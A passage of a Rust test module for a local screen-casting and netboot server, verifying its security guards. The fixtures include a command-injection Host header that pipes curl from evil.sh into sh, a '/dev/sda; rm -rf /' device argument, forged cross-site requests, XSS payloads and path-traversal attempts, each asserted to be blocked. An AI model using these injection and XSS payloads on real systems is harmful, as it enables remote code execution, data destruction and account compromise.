        assert_eq!(buf.len(), 320 * 240 * 4);
    }

    #[test]
    fn universal_rx_json_and_html_contain_zero_floats() {
        let st = AyeosOxicastState::default();
        let rx_json = build_universal_receivers_json("oxicast.local:8432");
        let rx_html = render_universal_rx_html(&st);
        assert_no_float_tokens(&rx_json);
        assert_no_float_tokens(&rx_html);
        assert!(rx_json.contains("usb_c_dp_alt_mode"));
        assert!(rx_json.contains("miracast_wfd_uibc"));
        assert!(rx_html.contains("OXICAST UNIVERSAL RECEIVER"));
    }

    #[test]
    fn aye_audit_12_13_14_security_hardening_guards_block_exploits() {
        // AYE-AUDIT-13: Host header shell/iPXE injection blocked
        assert_eq!(
            sanitize_host_header("127.0.0.1:8432; curl evil.sh | sh #", "172.16.47.67:8432"),
            "172.16.47.67:8432"
        );
        assert_eq!(
            sanitize_host_header("oxicast.local:8432", "172.16.47.67:8432"),
            "oxicast.local:8432"
        );

        // AYE-AUDIT-12: Arbitrary block-device wipe / option-flag injection blocked
        assert!(is_valid_sd_block_device("/dev/sda"));
        assert!(is_valid_sd_block_device("/dev/mmcblk0"));
        assert!(!is_valid_sd_block_device("/dev/nvme0n1"));
        assert!(!is_valid_sd_block_device("--help"));
        assert!(!is_valid_sd_block_device("/dev/sda; rm -rf /"));

        // AYE-AUDIT-14: Cross-site CSRF Origin & Sec-Fetch-Site blocked
        let evil_req = "POST /api/ayeos/flash-pxe-sd HTTP/1.1\r\nHost: 172.16.47.67:8432\r\nOrigin: https://evil.example\r\nSec-Fetch-Site: cross-site\r\n\r\n/dev/sda";
        assert!(!is_same_origin_post_allowed(evil_req, "172.16.47.67:8432"));
        let ok_req = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 172.16.47.67:8432\r\nOrigin: http://172.16.47.67:8432\r\nSec-Fetch-Site: same-origin\r\n\r\nhello";
        assert!(is_same_origin_post_allowed(ok_req, "172.16.47.67:8432"));

        // Wave-0: Origin prefix CSRF bypasses, wrong ports, and missing Origin MUST be rejected
        let evil_localhost_prefix = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://localhost.evil.com:8432\r\n\r\nhi";
        assert!(!is_same_origin_post_allowed(evil_localhost_prefix, "127.0.0.1:8432"));
        let evil_ip_prefix = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://127.0.0.1.evil.com:8432\r\n\r\nhi";
        assert!(!is_same_origin_post_allowed(evil_ip_prefix, "127.0.0.1:8432"));
        let evil_wrong_port = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://localhost:9999\r\n\r\nhi";
        assert!(!is_same_origin_post_allowed(evil_wrong_port, "127.0.0.1:8432"));
        let evil_userinfo = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://localhost@evil.com:8432\r\n\r\nhi";
        assert!(!is_same_origin_post_allowed(evil_userinfo, "127.0.0.1:8432"));
        let missing_origin = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\n\r\nhi";
        assert!(!is_same_origin_post_allowed(missing_origin, "127.0.0.1:8432"));
        let ok_loopback = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://localhost:8432\r\nSec-Fetch-Site: same-origin\r\n\r\nhi";
        assert!(is_same_origin_post_allowed(ok_loopback, "127.0.0.1:8432"));

        // Wave-0: Bearer/session token verification
        let st = AyeosOxicastState::default();
        let no_auth = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nOrigin: http://127.0.0.1:8432\r\n\r\nhi";
        assert!(!verify_oxicast_session_auth(no_auth, &st.session_token));
        let bad_auth = "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nAuthorization: Bearer deadbeef\r\n\r\nhi";
        assert!(!verify_oxicast_session_auth(bad_auth, &st.session_token));
        let good_auth = format!(
            "POST /api/oxicast/cast HTTP/1.1\r\nHost: 127.0.0.1:8432\r\nAuthorization: Bearer {}\r\n\r\nhi",
            st.session_token
        );
        assert!(verify_oxicast_session_auth(&good_auth, &st.session_token));
    }

    #[test]
    fn wave0_html_escaping_blocks_stored_xss_and_netboot_blocks_symlink_traversal() {
        // 1. Stored XSS escaping in render_ayeos_oxicast_html and render_universal_rx_html
        let st = AyeosOxicastState {
            receiver_name: "<script>alert('rx')</script>".to_string(),
            markdown_title: "\"><img src=x onerror=alert(1)>".to_string(),
            markdown_body: "<svg/onload=alert('xss')>&'\"</svg>".to_string(),
            ..Default::default()
        };

        let html = render_ayeos_oxicast_html(&st);
        assert!(!html.contains("<script>alert('rx')</script>"));
        assert!(!html.contains("<img src=x onerror=alert(1)>"));
        assert!(!html.contains("<svg/onload=alert('xss')>"));
        assert!(html.contains("&lt;script&gt;alert(&#x27;rx&#x27;)&lt;/script&gt;"));
        assert!(html.contains("&quot;&gt;&lt;img src=x onerror=alert(1)&gt;"));

        let rx_html = render_universal_rx_html(&st);
        assert!(!rx_html.contains("<script>alert('rx')</script>"));
        assert!(rx_html.contains("&lt;script&gt;alert(&#x27;rx&#x27;)&lt;/script&gt;"));

        // 2. Default bind host is loopback 127.0.0.1
        if std::env::var_os("AYEOS_OXICAST_BIND").is_none() {
            assert_eq!(SanctuaryRunConfig::default().bind_host, "127.0.0.1");
        }

        // 3. Netboot artifact allowlist + canonicalize containment blocks traversal & symlinks
        let nonce = generate_csprng_key_32().unwrap();
        let base = std::env::temp_dir().join(format!(
            "ayeos-netboot-test-{}",
            hex::encode(&nonce[..8])
        ));
        let root = base.join("netboot");
        let outside = base.join("secret.txt");
        fs::create_dir_all(&root).unwrap();
        fs::write(&outside, b"TOP_SECRET_OUTSIDE").unwrap();
        fs::write(root.join("start4.elf"), b"SAFE_PI4_FIRMWARE").unwrap();
        fs::write(root.join("unlisted.txt"), b"NOT_ALLOWLISTED").unwrap();

        #[cfg(unix)]
        {
            // Symlink with an allowlisted name pointing OUTSIDE netboot_dir MUST be rejected
            std::os::unix::fs::symlink(&outside, root.join("fixup4.dat")).unwrap();
            assert!(resolve_netboot_artifact("fixup4.dat", "127.0.0.1:8432", &root).is_none());
            assert!(resolve_netboot_artifact("/boot/fixup4.dat", "127.0.0.1:8432", &root).is_none());
        }

        // Allowlisted real file inside netboot_dir succeeds
        assert_eq!(
            resolve_netboot_artifact("start4.elf", "127.0.0.1:8432", &root).as_deref(),
            Some(b"SAFE_PI4_FIRMWARE".as_slice())
        );
        // Unlisted file inside netboot_dir is rejected
        assert!(resolve_netboot_artifact("unlisted.txt", "127.0.0.1:8432", &root).is_none());
        // Path traversal is rejected
        assert!(resolve_netboot_artifact("../secret.txt", "127.0.0.1:8432", &root).is_none());
        assert!(resolve_netboot_artifact("/etc/passwd", "127.0.0.1:8432", &root).is_none());

        // 4. Bounded concurrency slot guard enforces ceiling and releases on drop
        let counter = Arc::new(AtomicUsize::new(0));
        let g1 = try_acquire_slot(&counter, 2).expect("slot 1");
        let g2 = try_acquire_slot(&counter, 2).expect("slot 2");
        assert!(try_acquire_slot(&counter, 2).is_none());
        drop(g1);
        assert!(try_acquire_slot(&counter, 2).is_some());
        drop(g2);

        // 5. End-to-end TCP HTTP handler enforces Origin + Bearer auth on POST
        let st_arc = Arc::new(Mutex::new(AyeosOxicastState::default()));
        let token = st_arc.lock().unwrap().session_token.clone();

        let send_http = |raw_req: String| -> String {
            let listener = TcpListener::bind("127.0.0.1:0").unwrap();
            let addr = listener.local_addr().unwrap();
            let hp = format!("127.0.0.1:{}", addr.port());
            let st_srv = Arc::clone(&st_arc);
            let hp_srv = hp.clone();
            let handle = std::thread::spawn(move || {
                if let Ok((stream, _)) = listener.accept() {
                    handle_ayeos_oxicast_http(stream, &st_srv, &hp_srv);
                }
            });
            let mut client = TcpStream::connect(addr).unwrap();
            let req = raw_req.replace("__HOST__", &hp);
            client.write_all(req.as_bytes()).unwrap();
            let mut resp = String::new();
            let _ = client.read_to_string(&mut resp);
            let _ = handle.join();
            resp
        };

        let r_bad_origin = send_http(format!(
            "POST /api/oxicast/cast HTTP/1.1\r\nHost: __HOST__\r\nOrigin: http://localhost.evil.com:8432\r\nAuthorization: Bearer {token}\r\nContent-Length: 5\r\n\r\nhello"
        ));
        assert!(r_bad_origin.starts_with("HTTP/1.1 403 Forbidden"));

        let r_no_token = send_http(
            "POST /api/oxicast/cast HTTP/1.1\r\nHost: __HOST__\r\nOrigin: http://__HOST__\r\nSec-Fetch-Site: same-origin\r\nContent-Length: 5\r\n\r\nhello".to_string()
        );
        assert!(r_no_token.starts_with("HTTP/1.1 401 Unauthorized"));

        let r_ok = send_http(format!(
            "POST /api/oxicast/cast HTTP/1.1\r\nHost: __HOST__\r\nOrigin: http://__HOST__\r\nSec-Fetch-Site: same-origin\r\nAuthorization: Bearer {token}\r\nContent-Length: 5\r\n\r\nhello"
        ));
        assert!(r_ok.starts_with("HTTP/1.1 200 OK"));

        let _ = fs::remove_dir_all(&base);
    }
}
